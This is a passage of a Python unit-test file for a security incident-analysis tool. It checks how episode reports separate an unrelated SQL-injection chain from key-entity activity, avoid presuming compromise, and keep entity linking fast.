    def test_an_independent_chain_is_never_the_scenario(self):                       # R1
        self.assertEqual(self.ep["groups"], [])
        self.assertIsNone(self.ep["start"])
        self.assertEqual([[e["obj"]["f"]["id"] for e in g] for g in self.ep["unrelated"]], [["w1", "w2", "w3"]])

    def test_one_sourcetype_in_two_indexes_does_not_confirm_itself(self):            # R3
        for fid in ("w1", "w2", "w3"):
            self.assertEqual(ep_of(self.model, fid)["corr"], [])
        self.assertNotIn("; confirmed by", self.md)

    def test_the_story_tells_the_key_entity_and_not_the_unrelated_chain(self):       # R1, R2
        self.assertIn(f"Key entity {KEY} showed account lockout followed by a successful logon", self.story)
        self.assertIn("Not established from the pulled logs: initial access", self.story)
        for gone in ("most closely linked", "appears independent", "SQL injection"):
            self.assertNotIn(gone, self.story)

    def test_the_scenario_states_the_key_entity_evidence_and_no_initial_access(self):  # R2
        wh = EpisodeReportTest.section(self.md, "## What happened")
        sc = EpisodeReportTest.section(wh, "### Most likely scenario", "\n### ")
        self.assertIn("Initial access not established from the pulled logs", sc)
        self.assertIn(self.n["k1"], sc)
        for fid in ("w1", "w2", "w3"):
            self.assertNotIn(self.n[fid], sc)
        start = next(ln for ln in wh.splitlines() if "How it started" in ln)
        self.assertIn("initial access not established", start)
        self.assertNotIn(self.n["w1"], start)

    def test_the_unrelated_chain_is_listed_once_with_its_severity(self):            # R2, R5
        wh = EpisodeReportTest.section(self.md, "## What happened")
        un = EpisodeReportTest.section(wh, "### Unrelated activity", "\n### ")
        self.assertIn("SQL injection -> Command injection -> Credential in clear", un)
        self.assertIn("high", un)
        for fid in ("w1", "w2", "w3"):
            self.assertEqual(len(re.findall(rf"\b{self.n[fid]}\b", wh)), 1, (fid, wh))

    def test_a_chain_linked_to_the_key_entity_stays_the_scenario(self):            # positive control
        res, _ = unrelated_case(linked=True)
        ep = model_of(res)["episodes"]
        self.assertEqual([e["obj"]["f"]["id"] for e in ep["groups"][0]], ["w1", "w2", "w3", "k1"])
        self.assertEqual(ep["start"]["obj"]["f"]["id"], "w1")
        self.assertEqual(ep["unrelated"], [])

    def test_a_chain_a_key_entity_takes_part_in_is_told_so_by_that_key(self):     # #120
        from voyager.analyzers import incident
        from voyager.analyzers.incident import episodes
        from voyager.analyzers.incident.workspace.narrative import what_happened_narrative
        for keys, who in (({KEY}, KEY), ({KEY, "bob"}, "bob")):
            with self.subTest(who=who):
                res, snap = unrelated_case()
                res["findings"][0]["accounts"] = [who]
                model = incident.build(res, keys)
                model["cred_seeds"] = []
                model["episodes"] = episodes.build(res, model, keys)
                story = what_happened_narrative(res, model, snap, model["episodes"])
                self.assertIn(f"in which {who} takes part", story)
                self.assertNotIn("appears independent", story)

    def test_no_presumed_compromise_and_absence_said_of_the_key_entities_only(self):  # #122
        wh = EpisodeReportTest.section(self.md, "## What happened")
        self.assertNotIn("were compromised", wh)
        self.assertNotIn("- **Not seen**: commands", wh)
        self.assertIn("whether any commands ran", self.story)       # commands ran only in the unrelated chain

    def test_an_investigation_without_key_entities_keeps_its_generic_words(self):  # #122
        from voyager.analyzers import incident
        from voyager.analyzers.incident import episodes
        t = P0 + 10 * H
        res = {"period": [P0, P1], "hits": [], "kinds": {}, "keys": [], "windows": {},
               "findings": [_finding("w1", "web.sqli", WEB1, t, t + 60, sev="high", value="", hosts=["web-01"])]}
        model = incident.build(res, set())
        model["cred_seeds"] = []
        model["episodes"] = episodes.build(res, model, set())
        md = incident.markdown("Case", res, model)
        for claim in ("involve the key entities", "Their own episodes", "takes part in them"):
            self.assertNotIn(claim, md)
        self.assertIn("no scenario links them", md)

    def test_the_headline_counts_sourcetypes_and_leads_only_with_a_key_linked_chain(self):  # R1, R4
        from voyager.analyzers.incident.behaviour import verdict
        from voyager.analyzers.incident.behaviour.origins import _independent_source_id
        self.assertEqual(_independent_source_id(source=WEB1), _independent_source_id(source=WEB2))
        self.assertNotEqual(_independent_source_id(source=WEB1), _independent_source_id(source=DC))
        web, key = {"eps": ["E1", "E2"]}, {"eps": ["E4"]}
        self.assertEqual(verdict.lead_and_unrelated([web, key], {"E4"}), (key, [web]))
        self.assertEqual(verdict.lead_and_unrelated([web], {"E4"}), (None, [web]))
        self.assertEqual(verdict.lead_and_unrelated([web, key], None), (web, [key]))
        # #121: a chain resting on no episode leads only when a key entity is directly in it
        bob = {"eps": [], "accts_disp": ["bob"], "hosts_disp": ["other.example.net"], "ips_canon": set()}
        alice = {"eps": [], "accts_disp": ["EXAMPLE\\alice"], "hosts_disp": [], "ips_canon": set()}
        self.assertEqual(verdict.lead_and_unrelated([bob], {"E4"}, ["alice"]), (None, [bob]))
        self.assertEqual(verdict.lead_and_unrelated([bob, alice], {"E4"}, ["alice"]), (alice, [bob]))
        self.assertEqual(verdict.lead_and_unrelated([bob], None, []), (bob, []))
        # #121: no episode model (or an empty one) never lets an uncited chain lead past the key entities
        self.assertEqual(verdict.lead_and_unrelated([bob], None, ["alice"]), (None, [bob]))
        self.assertEqual(verdict.lead_and_unrelated([bob, alice], None, ["alice"]), (alice, [bob]))
        self.assertEqual(verdict.lead_and_unrelated([bob], set(), ["alice"]), (None, [bob]))

    def test_same_source_entity_linking_scales_linearly(self):
        """Many same-source, same-rule findings sharing an entity must not degrade into O(N^2) scanning."""
        import time
        from voyager.analyzers.incident import episodes

        t0 = P0 + H
        steps = [
            {
                "f": {"id": f"f{i}", "rule": "linux.exec", "title": f"alice ran id #{i}",
                      "t0": t0 + i, "t1": t0 + i, "source": "os · corp:audit", "st": "corp:audit",
                      "sev": "low", "accounts": ["alice"], "hosts": ["srv1.corp"], "addresses": ["192.0.2.10"]},
                "hits": set(), "ents": {("account", "alice"): "alice", ("host", "srv1.corp"): "srv1.corp"},
                "hosts": ["srv1.corp"], "phase": "execution",
            }
            for i in range(1500)
        ]
        model = {"context": [], "steps": steps, "wide": [], "keys": ["target"]}
        res = {"windows": {}, "kinds": {}, "hits": (), "period": [t0, t0 + 2000]}
        start = time.perf_counter()
        out = episodes.build(res, model)
        elapsed = time.perf_counter() - start
        self.assertEqual(len(out["all"]), 1500)
        self.assertEqual(out["chain"], [])
        self.assertLess(elapsed, 0.5, f"episodes.build took {elapsed:.3f}s")


if __name__ == "__main__":
    unittest.main()
